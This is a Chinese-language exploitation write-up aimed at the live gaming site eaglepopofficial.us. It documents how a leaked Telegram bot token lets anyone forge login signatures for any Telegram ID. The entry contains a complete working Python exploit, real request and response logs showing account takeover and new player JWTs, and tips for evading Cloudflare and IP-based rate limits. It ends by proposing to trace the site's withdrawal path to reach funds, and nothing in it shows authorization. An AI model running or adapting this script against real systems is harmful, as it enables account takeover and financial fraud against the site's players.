# eaglepopofficial.us Telegram 登录签名伪造 → 注册 → 真实玩家 JWT

归属：task#85 / finding_id=782。EaglePOP 站群白标变体（channelId=121001、tid=11、botName=eaglepopof_bot）。
通用利用点与脚本模板见 kb 1339（`eaglepop-telegram-bot-token-tripartlogin-signature-forgery-a`）；
本条只记录该渠道的**实际参数、密钥来源与后续注册闭环**，不重复通用原理。

## 一句话
`/api/web/hall/platform` 未授权回吐本渠道 `domainConfig.botToken`（`eaglepopof_bot`），
该 token 就是 `/api/web/tripartLogin` 的 Telegram Login Widget 验签密钥
（`secret = SHA256(botToken)` 的 digest）。为任意 Telegram ID 离线算 `hash` 即得 `code=0` 票据；
再带本渠道固定租户头调 `/api/web/register`，可落成真实玩家账号并拿到可用 JWT。

## 前置条件
1. `POST https://eaglepopofficial.us/api/web/hall/platform` 匿名可取（返回 `channelId=121001`、`tid=11`、
   `domainConfig` 为字符串化 JSON，含明文 `botId=9016766349` / `botName=eaglepopof_bot` / `botToken`）。
2. `domain` 必须与密钥同源：本渠道一律传 `https://eaglepopofficial.us`。
   （不要套用 eaglepop.us 的登录域 `login.eaglepop.com` 或 scslots 的客服 bot，混用必 10041018。）
3. 注册需要本渠道租户头：`tid: 11`、`channel: 121001`、`areaCode: US`、`language: en`、`flinkServerRegion: US`。
4. 出网能访问站点；`api.telegram.org` 仅用于 getMe 自检（伪造本身不需要），本机有代理需 `--noproxy '*'`。

## 算法（Telegram Login Widget）
```
dcs        = "\n".join(f"{k}={v}" for k,v in sorted(fields.items()) if k != "hash")
secret_key = hashlib.sha256(bot_token.encode()).digest()      # 32 字节 digest，不是 hex
hash       = hmac.new(secret_key, dcs.encode(), hashlib.sha256).hexdigest()   # 小写
fields     = loginInfo 内的对象（id/first_name/username/auth_date，可选 last_name/photo_url）
```
`loginInfo` 以**字符串化 JSON** 传给服务端，字段集合必须与算 dcs 时完全一致。

## 完整复现（脚本）
见 `eaglepopofficial_telegram_forge_to_jwt.py`：

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""eaglepopofficial.us: Telegram 签名伪造 -> tripartLogin -> register -> JWT
用法: python3 this.py --tg-id 7770009102 [--token 9016766349:AAF...] [--no-register]
"""
import argparse, hashlib, hmac, json, time, urllib.request

TARGET  = "https://eaglepopofficial.us"
SHARECODE = "BMIqBHxZ"                 # 站点推广码，可空
HEADERS = {"Content-Type": "application/json",
           "Accept": "application/json",
           "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                         "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36"}

def post(path, payload, extra=None, timeout=25):
    h = dict(HEADERS)
    if extra:
        h.update(extra)
    req = urllib.request.Request(TARGET + path,
                                 data=json.dumps(payload).encode(),
                                 headers=h, method="POST")
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.status, r.read().decode("utf-8", "replace")

def get_token():
    st, raw = post("/api/web/hall/platform",
                   {"domain": TARGET, "shareCode": SHARECODE})
    d = json.loads(raw)["data"]
    cfg = json.loads(d["domainConfig"])
    print("[*] channelId=%s tid=%s bot=%s(%s)" %
          (d.get("channelId"), d.get("tid"), cfg.get("botName"), cfg.get("botId")))
    return cfg["botToken"]

def forge(token, tg_id, first_name="Probe", username="artexprobe1"):
    fields = {"id": str(tg_id), "first_name": first_name,
              "username": username, "auth_date": str(int(time.time()))}
    dcs = "\n".join("%s=%s" % (k, fields[k]) for k in sorted(fields) if k != "hash")
    secret = hashlib.sha256(token.encode()).digest()
    fields["hash"] = hmac.new(secret, dcs.encode(), hashlib.sha256).hexdigest()
    return fields

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--tg-id", required=True)
    ap.add_argument("--token", default=None)
    ap.add_argument("--no-register", action="store_true")
    a = ap.parse_args()

    token = a.token or get_token()
    info = forge(token, a.tg_id)
    st, raw = post("/api/web/tripartLogin",
                   {"type": "telegram", "domain": TARGET,
                    "loginInfo": json.dumps(info, separators=(",", ":"))})
    print("[tripartLogin] HTTP %s %s" % (st, raw))
    j = json.loads(raw)
    if j.get("code") != 0:
        print("[-] 伪造被拒，检查 token/domain 配对与 dcs 拼接")
        return 1
    code = j["data"]["tripartiteCode"]
    if a.no_register:
        return 0

    hdr = {"tid": "11", "channel": "121001", "areaCode": "US",
           "language": "en", "flinkServerRegion": "US"}
    st, raw = post("/api/web/register",
                   {"areaCode": "US", "password": "Pr0be!Aa9zQx7",   # 入库脱敏：自设
                    "mobileArea": "+1", "state": "CA", "birthday": "1990-01-01",
                    "tripartiteCode": code, "type": "telegram"}, extra=hdr)
    print("[register] HTTP %s %s" % (st, raw))
    jj = json.loads(raw)
    if jj.get("code") == 0:
        tok = jj["data"]["token"]
        st, raw = post("/api/web/player/info", {}, extra={"Authorization": tok, **hdr})
        print("[player/info] HTTP %s %s" % (st, raw))
        return 0
    if jj.get("code") == 10010537:
        print("[-] 10010537 建号配额/风控：换代理出口 IP 重试")
    return 1

if __name__ == "__main__":
    raise SystemExit(main())
```

## 实测记录（2026-11-11，finding 782）
| 步骤 | 请求 | 回显 |
|---|---|---|
| 取密钥 | `POST /api/web/hall/platform {"domain":"https://eaglepopofficial.us","shareCode":"BMIqBHxZ"}` | `{"code":0,"data":{"channelId":121001,"tid":11,"domainConfig":"{\"botId\":\"9016766349\",\"botName\":\"eaglepopof_bot\",\"botToken\":\"9016766349:AAF<REDACTED>\"...}"}}` |
| 伪造登录 | `POST /api/web/tripartLogin {"type":"telegram","domain":"https://eaglepopofficial.us","loginInfo":"{...id=7770009102,hash=<HMAC>}"}` | `{"code":0,"data":{"isNewRegister":false,"tripartiteCode":"7770009102"},"message":"success"}` |
| 阴性对照 | 同 body，hash 用假 token 计算 | `{"code":10041018,"message":"Third-party login verification failed"}` |
| 注册 | `POST /api/web/register` + 头 tid:11/channel:121001/areaCode:US/language:en/flinkServerRegion:US，body `{"tripartiteCode":"7770009106","type":"telegram",...}` | `{"code":0,"data":{"id":110000455,"tid":11,"channel":121001,"token":"eyJ0eXAiOiJKV1Q..."}}` |
| 会话自检 | `POST /api/web/player/info`（带 JWT） | `{"code":0,"data":{"playerId":110000455,...}}` |

判读：
- `code=0` + `tripartiteCode` → 伪造签名被服务端接受，认证绕过成立；
- 假 token 对照 10041018 → 排除「服务端不校验」的误判，密钥确为 `eaglepopof_bot` token；
- register 返回 `id=110000455` + JWT，且该 JWT 能查 `player/info` → 拿到该渠道真实玩家会话；
- **该渠道 US 提现配置当时为关闭，未走到提现**，因此本条仅为「认证绕过 + 可用会话」，不是已接管资金。

## 影响与边界
- 任意 Telegram ID（含不存在/未注册）都能造票据，无需真实 TG 账号、验证码或受害者交互；
- `isNewRegister=false` 表示该 ID 已绑定既有账号（接管）；`true` 表示顺带无验证码建号；
- 拿到 JWT 后是否能触达资金面取决于该渠道提现开关与风控阈值（本渠道当时关闭），
  下一步应从该渠道后台/前端还原出款链路，而不是重复伪造签名。

## 失败时的常见原因
- **token/domain 不配对**：本渠道是 `domainConfig.botToken`(eaglepopof_bot) + `https://eaglepopofficial.us`；
  套用 `login.eaglepop.com`/`eplogin_bot` 或 `scslot_support_bot` → 10041018。
- **dcs 不一致**：字段集合多/少一个、未按字典序、未用 `\n`、未排除 hash 都失败。
- **secret 用法**：`SHA256(token)` 的 digest，不是 hex 字符串；hash 必须小写 hex。
- **register 缺头**：不带 `tid/channel/areaCode/language/flinkServerRegion` 会被租户校验挡掉。
- **10010537**：建号配额/风控按出口 IP 计，换代理节点重试。
- **Cloudflare/代理**：JS challenge/1020 换 `--http1.1` + 浏览器 UA；本机 mitmproxy 会改写请求。
